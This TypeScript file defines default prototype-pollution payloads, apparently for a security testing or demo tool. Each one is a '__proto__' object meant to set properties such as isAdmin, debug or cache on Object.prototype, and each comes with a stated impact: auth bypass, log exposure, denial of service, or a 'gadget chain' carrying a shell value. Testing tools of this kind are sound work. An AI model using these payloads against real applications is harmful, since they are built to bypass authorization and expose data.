import { PayloadOption } from '@/types';

function makeProtoPayload(values: Record<string, unknown>): Record<string, unknown> {
  const o = Object.create(null);
  (o as Record<string, unknown>)["__proto__"] = values;
  return o as Record<string, unknown>;
}

export const DEFAULT_PAYLOADS: PayloadOption[] = [
  {
    id: 'proto-admin',
    name: 'Privilege Escalation',
    description: 'Pollutes Object.prototype with { isAdmin: true }',
    impact: 'Bypasses auth checks throughout the application',
    payload: makeProtoPayload({ isAdmin: true })
  },
  {
    id: 'proto-debug',
    name: 'Log Exfiltration',
    description: 'Pollutes Object.prototype with { debug: true }',
    impact: 'Enables debug mode and exposes sensitive logs',
    payload: makeProtoPayload({ debug: true })
  },
  {
    id: 'proto-cache',
    name: 'DoS/Cache Bypass',
    description: 'Pollutes Object.prototype with { cache: false, ttl: 0 }',
    impact: 'Disables caching and causes performance degradation',
    payload: makeProtoPayload({ cache: false, ttl: 0 })
  },
  {
    id: 'proto-gadget',
    name: 'Gadget Chain',
    description: 'Pollutes Object.prototype with multiple properties',
    impact: 'Creates multiple attack vectors for exploitation',
    payload: makeProtoPayload({ isAdmin: true, debug: true, bypass: true, shell: 'echo pwned' })
  },
  {
    id: 'custom',
    name: 'Custom Payload',
    description: 'Create your own prototype pollution payload',
    impact: 'Custom attack vector based on your payload',
    payload: makeProtoPayload({ custom: 'value' })
  }
];
